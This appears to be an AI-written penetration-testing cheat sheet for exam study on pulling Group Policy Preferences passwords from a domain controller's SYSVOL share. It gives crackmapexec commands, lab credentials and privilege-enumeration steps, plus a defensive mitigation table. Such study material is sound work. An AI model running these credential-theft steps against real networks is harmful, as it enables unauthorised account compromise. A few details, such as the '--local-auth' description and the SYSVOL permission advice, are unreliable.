
---

### 📋 Part 2: The Cheat Sheet


---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "GPO"
  - "Credential Access"
date: "2026-09-03"
status: complete
difficulty: intermediate
---

# Group Policy Preferences (GPP) Enumeration

> **🎯 Objective:** Exploit legacy Group Policy Preferences (GPP) misconfigurations to extract decrypted, plaintext credentials from the Domain Controller's SYSVOL share.

---

## 📋 Overview

Group Policy Preferences (GPP) allowed administrators to push configuration settings (like local user creation or autologin) via XML files stored in the `SYSVOL` network share. Microsoft encrypted the passwords in these files using a **static, publicly known AES key**. Because `SYSVOL` is readable by all authenticated domain users, attackers can easily download and decrypt these passwords. 

*Note: While Microsoft patched the creation of new GPP passwords in 2014, legacy XML files frequently persist in enterprise environments.*

**Key Concepts:**
- SYSVOL Share Accessibility
- GPP Decryption (Public AES Key)
- `gpp_password` vs. `gpp_autologin` Modules
- Credential Validation

---

## 🔍 Phase 1: Discovery & Execution

*Prerequisite: You need at least one valid set of domain credentials to authenticate and read the SYSVOL share.*

### 1. Hunt for GPP Passwords
```bash
# Scan for XML files containing pushed passwords (Groups.xml, Services.xml, etc.)
crackmapexec smb <TARGET_IP> -u <valid_user> -p '<valid_pass>' -M gpp_password
```

### 2. Hunt for GPP Autologin Credentials
```bash
# Specifically target Registry.xml files configured for automatic machine logon
crackmapexec smb <TARGET_IP> -u <valid_user> -p '<valid_pass>' -M gpp_autologin
```

> [!TIP] Module Output Breakdown
> When successful, the module output will show:
> - `[+] Found SYSVOL share`
> - The exact path to the vulnerable XML file (e.g., `.../MACHINE/Preferences/Groups/Groups.xml`)
> - `Password: <Decrypted_Plaintext_Password>`
> - Account flags (e.g., `neverExpires: 1`, `acctDisabled: 0`)

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Plaintext Password in `Groups.xml` | Immediate compromise of the targeted local/domain account | High |
| Autologin Credentials in `Registry.xml` | Compromise of the account used for auto-login (often a privileged service account) | High |
| `neverExpires: 1` Flag | Indicates a persistent, long-term credential that is highly valuable for persistence | Medium |

---

## ⚔️ Phase 3: Exploitation & Validation

Always validate extracted credentials immediately. An account may have been disabled or the password rotated since the GPO was created.

### Step 1: Validate Extracted Credentials
```bash
# Test the first found account
crackmapexec smb <TARGET_IP> -u engels -p 'Inlanefreight1998!'

# Test the second found account
crackmapexec smb <TARGET_IP> -u kiosko -p 'SimplePassword123!'
```

### Step 2: Enumerate New Privileges
If validation is successful (`[+]`), immediately check what the new account can do:
```bash
# Check group memberships
crackmapexec smb <TARGET_IP> -u engels -p 'Inlanefreight1998!' --groups

# Check accessible SMB shares
crackmapexec smb <TARGET_IP> -u engels -p 'Inlanefreight1998!' --shares

# Check for local admin rights (Pwn3d!)
crackmapexec smb <TARGET_IP> -u engels -p 'Inlanefreight1998!' --local-auth
```

---

## 🗺️ Exam Mental Model

```text
Obtain Initial Foothold -> Run CME gpp_password & gpp_autologin Modules -> Extract Decrypted Passwords -> Validate Credentials -> Enumerate New Access Level -> Pivot to Higher Privileges.
```

> [!SUCCESS] GPP Hunting Rule of Thumb
> Always run GPP modules immediately after gaining *any* valid domain credential. It is a low-effort, high-reward check that requires no special privileges and often yields immediate administrative access.

---

## 🛡️ Defensive Perspective

| Misconfiguration | Detection | Mitigation |
|---|---|---|
| Legacy GPP Passwords | File Integrity Monitoring (FIM) on SYSVOL for `Groups.xml` or `Registry.xml` containing `cpassword` attributes. | Delete legacy GPOs. Use Microsoft LAPS or Group Managed Service Accounts (gMSA) for local admin passwords. |
| SYSVOL Over-Permissioning | Auditing tools detecting non-standard read access to SYSVOL. | Ensure SYSVOL permissions are strictly limited to `Authenticated Users` (Read) and `Domain Admins` (Write). |
| Autologin Registry Keys | Endpoint Detection and Response (EDR) alerts on plaintext password storage in Registry. | Disable autologin via GPO; use secure credential managers or dedicated service accounts without interactive logon rights. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. GPP passwords are encrypted with a **publicly known AES key**, making them trivial to decrypt.
> 2. The `SYSVOL` share is readable by **all authenticated domain users** by default.
> 3. Use `-M gpp_password` for general credential hunting and `-M gpp_autologin` for registry-based auto-login credentials.
> 4. Always validate found credentials with a standard CME authentication check before attempting to use them.
> 5. Look for the `neverExpires: 1` flag in the output, as it indicates a highly stable, long-term credential.

---

## 🔗 Related Topics

- [[Active Directory: SYSVOL & Netlogon Shares]]
- [[Credential Access: LAPS (Local Administrator Password Solution)]]
- [[Post-Exploitation: SMB Share Enumeration]]
- [[Impacket: findGPO.py]]

---

## 🧪 Practice

- [ ] Gain a low-privileged foothold on an Active Directory lab machine.
- [ ] Run the `gpp_password` module and identify the decrypted password in the output.
- [ ] Run the `gpp_autologin` module and extract the autologin credentials.
- [ ] Validate both sets of credentials and check if the new accounts have local admin rights (`--local-auth`) or domain group memberships (`--groups`).
```

Let me know if you are ready for the next section, or if you want to explore how to manually decrypt a `cpassword` hash using Python or PowerShell just to understand the mechanics behind the CME module!